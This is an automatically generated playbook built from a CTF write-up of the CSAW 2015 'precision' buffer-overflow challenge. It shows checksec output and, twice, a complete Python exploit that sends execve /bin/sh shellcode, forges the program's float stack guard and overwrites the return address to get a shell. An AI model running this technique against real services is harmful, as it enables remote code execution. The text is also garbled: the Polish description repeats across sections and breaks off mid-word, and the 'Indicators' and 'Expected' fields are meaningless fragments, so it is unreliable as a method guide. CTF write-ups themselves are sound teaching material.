# pwn 100 precision

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-66C59DFBEB67C8CD`
> Repository: p4-team/ctf
> Original path: 2015-09-16-csaw/pwn_100_precision/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2015-09-16-csaw/pwn_100_precision/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 2015 09 16 CSAW
**Difficulty:** 

## Description

ENG nc {target_ip} 1259 precision_a8f6f0590c177948fe06c76a1831e650 Pobieramy udostępnioną binarkę i na początek sprawdzamy jakie utrudnienia przygotowali nam autorzy. Krótka analiza w IDA pokazuje nam, że program: 1. Realizuje własną wariację stack guard (dla małego utrudnienia jako liczbę zmiennoprzecinkową). 2. Wypisuje adres bufora oraz za pomocą scanf pobiera do niego od nas dane (za pomocą specyfikatora %s nieograniczającego wielkość). 3. Sprawdza wartość cookie/canary, wypisuje nasz bufor i wychodzi za pomocą zwykłego ret. Mamy więc do czynienia z prostym buffer overflow z umieszczeniem shellcode'u na stosie (brak NX oraz podany adres bufora). Oraz wynik: <REDACTED_FLAG>

## Concept

ENG nc {target_ip} 1259 precision_a8f6f0590c177948fe06c76a1831e650 Pobieramy udostępnioną binarkę i na początek sprawdzamy jakie utrudnienia przygotowali nam autorzy. Krótka analiza w IDA pokazuje nam, że program: 1. Realizuje własną wariację stack guard (dla małego utrudnienia jako liczbę zmiennoprzecinkową). 2. Wypisuje adres bufora oraz za pomocą scanf pobiera do niego od nas dane (za pomocą specyfikatora %s nieograniczającego wielkość). 3. Sprawdza wartość cookie/canary, wypisuje nasz bufor i wychodzi za pomocą zwykłego ret. Mamy więc do czynienia z prostym buffer overflow z umieszczeniem shellcode'u na stosie (brak NX oraz podany adres bufora). Oraz wynik: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for pwn 100 precision and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PL
- PL (command 2)
- ENG version
- ENG version (command 2)

## Tools

netcat, python, checksec, file

## Phases

### analysis: PL

ENG nc {target_ip} 1259 precision_a8f6f0590c177948fe06c76a1831e650 Pobieramy udostępnioną binarkę i na początek sprawdzamy jakie utrudnienia przygotowali nam autorzy. Krótka analiza w IDA pokazuje nam, że program: 1. Realizuje własną wariację stack guard (dla małego utrudnienia jako liczbę zmiennoprzecinkową). 2. Wypisuje adres bufora oraz za pomocą scanf pobiera do niego od nas dane (za pomocą specyfikatora %s nieograniczającego wielkość). 3. Sprawdza wartość cookie/canary, wypisuje nasz bufo

```bash
# checksec.sh --file precision
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      FILE
Partial RELRO   No canary found   NX disabled   No PIE          No RPATH   No RUNPATH   precision
```

### analysis: PL (command 2)

ENG nc {target_ip} 1259 precision_a8f6f0590c177948fe06c76a1831e650 Pobieramy udostępnioną binarkę i na początek sprawdzamy jakie utrudnienia przygotowali nam autorzy. Krótka analiza w IDA pokazuje nam, że program: 1. Realizuje własną wariację stack guard (dla małego utrudnienia jako liczbę zmiennoprzecinkową). 2. Wypisuje adres bufora oraz za pomocą scanf pobiera do niego od nas dane (za pomocą specyfikatora %s nieograniczającego wielkość). 3. Sprawdza wartość cookie/canary, wypisuje nasz bufo

```python
import socket

s = socket.socket()
s.connect(('{target_ip}', 1259))

buf_addr = s.recv(17)[8:16]

s.send('31c0b03001c430c050682f2f7368682f62696e89e389c1b0b0c0e804cd80c0e803cd80'.decode('hex').ljust(128, 'a')) # shellcode: execve /bin/sh
s.send('a5315a4755155040'.decode('hex')) # stack guard
s.send('aaaaaaaaaaaa') # padding
s.send(buf_addr.decode('hex')[::-1]) # ret: buffer address
s.send('\n')
print (s.recv(9999))
s.send('cat flag\n')
print (s.recv(9999))
s.close()
```

### analysis: ENG version

nc {target_ip} 1259 precision_a8f6f0590c177948fe06c76a1831e650 We download the binary and start with checking what kind of obstacles were prepared: Short analysis in IDA shows us that the binary: 1. Implements a custom stack guard (to make it a little bit harder, as s floating point number). 2. Prints the buffer address and uses scanf to read input data (with %s without limiting the size of input) 3. Checks the value of canary, prints the buffer and exits with ret. Therefore, we are dealing wi

```bash
# checksec.sh --file precision
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      FILE
Partial RELRO   No canary found   NX disabled   No PIE          No RPATH   No RUNPATH   precision
```

**Expected:** shows us that the binary: 1.

### analysis: ENG version (command 2)

nc {target_ip} 1259 precision_a8f6f0590c177948fe06c76a1831e650 We download the binary and start with checking what kind of obstacles were prepared: Short analysis in IDA shows us that the binary: 1. Implements a custom stack guard (to make it a little bit harder, as s floating point number). 2. Prints the buffer address and uses scanf to read input data (with %s without limiting the size of input) 3. Checks the value of canary, prints the buffer and exits with ret. Therefore, we are dealing wi

```python
import socket

s = socket.socket()
s.connect(('{target_ip}', 1259))

buf_addr = s.recv(17)[8:16]

s.send('31c0b03001c430c050682f2f7368682f62696e89e389c1b0b0c0e804cd80c0e803cd80'.decode('hex').ljust(128, 'a')) # shellcode: execve /bin/sh
s.send('a5315a4755155040'.decode('hex')) # stack guard
s.send('aaaaaaaaaaaa') # padding
s.send(buf_addr.decode('hex')[::-1]) # ret: buffer address
s.send('\n')
print (s.recv(9999))
s.send('cat flag\n')
print (s.recv(9999))
s.close()
```

**Expected:** shows us that the binary: 1.

## Source

- Repository: `p4-team/ctf`
- Path: `2015-09-16-csaw/pwn_100_precision/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2015-09-16-csaw/pwn_100_precision/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
